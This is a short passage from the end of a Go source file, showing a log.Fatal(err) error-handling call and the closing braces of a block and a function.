		log.Fatal(err)
	}
}
